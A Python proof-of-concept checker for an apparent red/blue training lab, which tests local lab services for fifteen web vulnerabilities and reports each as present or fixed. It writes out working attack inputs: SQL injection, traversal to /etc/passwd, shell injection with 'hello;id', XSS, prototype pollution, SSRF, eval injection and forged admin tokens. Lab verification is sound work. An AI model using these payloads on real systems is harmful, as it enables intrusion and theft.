#!/usr/bin/env python3
"""
Objective PoC checks for the red/blue lab target.

Each check proves (or disproves) that one concrete vulnerability is present.
Exit codes:
  0  -> VULN PRESENT   (the PoC worked: vulnerability is live)
  3  -> VULN ABSENT    (the PoC failed the "vulnerable" way: looks fixed)
  2  -> INCONCLUSIVE   (target unreachable / environment problem / unexpected)

Usage:
  python3 checks/run_check.py <check_id> --api http://127.0.0.1:5050 --svc http://127.0.0.1:5051
  python3 checks/run_check.py ssrf_fetch --api URL --svc URL --fetch-target URL_IN_NET

Check ids:
  python-api: sqli_search, idor_invoice, ssti_render, path_traversal,
              cmd_injection, xss_comments, forge_admin_token,
              debug_config_exposure
  node-svc:   proto_pollution, ssrf_fetch, eval_calc, forge_admin_stats
  miniapp:    idor_order, xss_reviews, negative_qty   (pass --app <base_url>)
"""
import argparse
import base64
import hashlib
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

EXIT_PRESENT = 0
EXIT_INCONCLUSIVE = 2
EXIT_FIXED = 3


def http(url, data=None, headers=None, timeout=10):
    """Returns (status_code, body_text). Raises URLError on network failure."""
    body = json.dumps(data).encode() if data is not None else None
    method = "POST" if body is not None else "GET"
    req = urllib.request.Request(url, data=body, headers=headers or {}, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def b64(s):
    return base64.b64encode(s.encode()).decode()


# ---------------- python-api checks ----------------

def check_sqli_search(api, svc):
    q = "x%' OR 1=1 -- "
    code, body = http(api + "/api/users/search?" + urllib.parse.urlencode({"q": q}))
    if "alice@example.local" in body and "bob@example.local" in body:
        return EXIT_PRESENT, "UNION/boolean PoC returned all users"
    if code == 200:
        return EXIT_FIXED, "query parameterized or filtered: only matching users returned"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_idor_invoice(api, svc):
    code, body = http(api + "/api/login", {"username": "bob", "password": "password123"})
    token = json.loads(body).get("token", "")
    code, body = http(api + "/api/invoices/1", headers={"X-Auth": token})
    if code == 200 and "ALICE-PRIVATE" in body:
        return EXIT_PRESENT, "bob read alice's invoice (no ownership check)"
    if code in (403, 404):
        return EXIT_FIXED, "ownership check rejects foreign invoice"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_ssti_render(api, svc):
    code, body = http(api + "/api/render?" + urllib.parse.urlencode({"tpl": "{{7*7}}"}))
    if "49" in body:
        return EXIT_PRESENT, "template expression evaluated: {{7*7}} -> 49"
    if code == 200:
        return EXIT_FIXED, "input rendered as plain text, not a template"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_path_traversal(api, svc):
    for name in ("/etc/passwd", "../" * 12 + "etc/passwd"):
        code, body = http(api + "/api/files?" + urllib.parse.urlencode({"name": name}))
        if "root:" in body:
            return EXIT_PRESENT, "read /etc/passwd via name=%r" % name
    return EXIT_FIXED, "path resolution confined to the data dir (PoC did not leak)"


def check_cmd_injection(api, svc):
    code, body = http(api + "/api/tools/label?" + urllib.parse.urlencode({"text": "hello;id"}))
    if re.search(r"uid=\d+", body):
        return EXIT_PRESENT, "shell metacharacters executed: second command ran"
    if code == 200:
        return EXIT_FIXED, "no shell interpolation of user input"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_xss_comments(api, svc):
    payload = "<img src=x onerror=alert(1)>"
    http(api + "/api/comments", {"text": payload})
    code, body = http(api + "/api/comments")
    if "<img src=x onerror" in body:
        return EXIT_PRESENT, "stored payload served unescaped in HTML"
    if "alert(1)" in body or code == 200:
        return EXIT_FIXED, "payload stored but escaped on output"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_forge_admin_token(api, svc):
    code, body = http(api + "/api/admin/panel", headers={"X-Auth": b64("admin")})
    if code == 200 and "ADMIN" in body:
        return EXIT_PRESENT, "unsigned token accepted: admin panel reached without login"
    if code in (401, 403):
        return EXIT_FIXED, "forged token rejected"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_debug_config_exposure(api, svc):
    code, body = http(api + "/api/debug/config")
    if "super-secret-key-2024" in body:
        return EXIT_PRESENT, "secret key exposed by unauthenticated debug endpoint"
    return EXIT_FIXED, "debug endpoint removed, protected, or no longer leaks secrets"


# ---------------- node-svc checks ----------------

def check_proto_pollution(api, svc):
    http(svc + "/api/merge", {"__proto__": {"admin": True}})
    code, body = http(svc + "/api/status")
    if '"admin":true' in body.replace(" ", ""):
        return EXIT_PRESENT, "Object.prototype polluted via /api/merge"
    if code == 200:
        return EXIT_FIXED, "merge is prototype-safe"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_ssrf_fetch(api, svc, fetch_target=None):
    # fetch_target: URL the node service is told to fetch. In docker-isolated
    # mode the python API is reachable in-network (e.g. http://redblue-python-api:5050),
    # not at the host-published 127.0.0.1 URL.
    target = (fetch_target or api) + "/health"
    code, body = http(svc + "/api/fetch-url", {"url": target})
    unescaped = body.replace('\\"', '"').replace(" ", "")
    if '"status":"ok"' in unescaped and "FETCH-ERROR" not in body:
        return EXIT_PRESENT, "server fetched attacker-controlled internal URL"
    if "FETCH-ERROR" in body:
        if "ECONNREFUSED" in body or "ENOTFOUND" in body:
            return EXIT_INCONCLUSIVE, "internal target unreachable (not an SSRF verdict)"
        return EXIT_FIXED, "outbound request blocked or validated"
    return EXIT_INCONCLUSIVE, "unexpected response: %s" % body[:120]


def check_eval_calc(api, svc):
    code, body = http(svc + "/api/calc?" + urllib.parse.urlencode({"expr": "process.version"}))
    if re.search(r"v\d+\.\d+\.\d+", body):
        return EXIT_PRESENT, "eval() executed arbitrary JS: process.version leaked"
    if code == 200:
        return EXIT_FIXED, "expression not evaluated as code"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_forge_admin_stats(api, svc):
    token = hashlib.md5(("admin" + "s3cr3t_k3y").encode()).hexdigest()
    code, body = http(svc + "/api/admin/stats", headers={"X-User": "admin", "X-Auth": token})
    if code == 200 and "ADM-STATS-OK" in body:
        return EXIT_PRESENT, "admin stats reached with token forged from hardcoded secret"
    if code in (401, 403):
        return EXIT_FIXED, "forged token rejected (secret rotated or scheme hardened)"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


# ---------------- miniapp (bookstore) checks ----------------

def _mini_login(app, username):
    code, body = http(app + "/api/login", {"username": username, "password": "password123"})
    if code != 200:
        raise RuntimeError("login %s -> HTTP %s" % (username, code))
    return json.loads(body)["token"]


def check_idor_order(app, svc):
    """Bob must not read alice's seeded order #1."""
    token = _mini_login(app, "bob")
    code, body = http(app + "/api/orders/1", headers={"X-Auth": token})
    if code == 200 and "alice" in body:
        return EXIT_PRESENT, "bob read alice's order (no ownership check, BR-4 broken)"
    if code in (403, 404):
        return EXIT_FIXED, "ownership check rejects a foreign order"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_xss_reviews(app, svc):
    """Review text must be rendered as text, not markup."""
    payload = "<img src=x onerror=alert(1)>"
    http(app + "/api/reviews", {"product_id": 1, "text": payload})
    code, body = http(app + "/api/products/1")
    if "<img src=x onerror" in body:
        return EXIT_PRESENT, "stored payload served unescaped in the product page"
    if "alert(1)" not in body or "&lt;img" in body or code == 200:
        return EXIT_FIXED, "payload stored but escaped on output (BR-6 respected)"
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


def check_negative_qty(app, svc):
    """A negative quantity must not produce a negative total."""
    token = _mini_login(app, "alice")
    code, body = http(app + "/api/orders",
                      {"items": [{"product_id": 1, "qty": -3}]},
                      headers={"X-Auth": token})
    if code == 200:
        try:
            total = float(json.loads(body)["order"]["total"])
        except Exception:
            return EXIT_INCONCLUSIVE, "cannot parse order total from response"
        if total < 0:
            return EXIT_PRESENT, "qty=-3 produced a negative total (%s)" % total
        return EXIT_FIXED, "negative quantity no longer yields a negative total"
    if code in (400, 409, 422):
        return EXIT_FIXED, "negative quantity rejected with HTTP %s" % code
    return EXIT_INCONCLUSIVE, "unexpected status %s" % code


CHECKS = {
    "sqli_search": check_sqli_search,
    "idor_invoice": check_idor_invoice,
    "ssti_render": check_ssti_render,
    "path_traversal": check_path_traversal,
    "cmd_injection": check_cmd_injection,
    "xss_comments": check_xss_comments,
    "forge_admin_token": check_forge_admin_token,
    "debug_config_exposure": check_debug_config_exposure,
    "proto_pollution": check_proto_pollution,
    "ssrf_fetch": check_ssrf_fetch,
    "eval_calc": check_eval_calc,
    "forge_admin_stats": check_forge_admin_stats,
    "idor_order": check_idor_order,
    "xss_reviews": check_xss_reviews,
    "negative_qty": check_negative_qty,
}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("check_id", choices=sorted(CHECKS))
    ap.add_argument("--api", default="http://127.0.0.1:5050")
    ap.add_argument("--svc", default="http://127.0.0.1:5051")
    ap.add_argument("--app", default=None, help="base URL of the miniapp target")
    ap.add_argument("--fetch-target", default=None,
                    help="URL the SSRF check asks the node service to fetch "
                         "(in-network python-api URL when running under docker isolation)")
    args = ap.parse_args()
    base = args.app or args.api
    try:
        if args.check_id == "ssrf_fetch":
            code, message = CHECKS[args.check_id](base, args.svc, args.fetch_target)
        else:
            code, message = CHECKS[args.check_id](base, args.svc)
    except (urllib.error.URLError, ConnectionError, OSError) as e:
        print("INCONCLUSIVE: target unreachable (%s)" % e)
        sys.exit(EXIT_INCONCLUSIVE)
    except Exception as e:
        print("INCONCLUSIVE: %s: %s" % (type(e).__name__, e))
        sys.exit(EXIT_INCONCLUSIVE)
    label = {EXIT_PRESENT: "VULN PRESENT", EXIT_FIXED: "FIXED", EXIT_INCONCLUSIVE: "INCONCLUSIVE"}
    print("%s [%s] %s: %s" % (args.check_id, label[code], args.check_id, message))
    sys.exit(code)


if __name__ == "__main__":
    main()
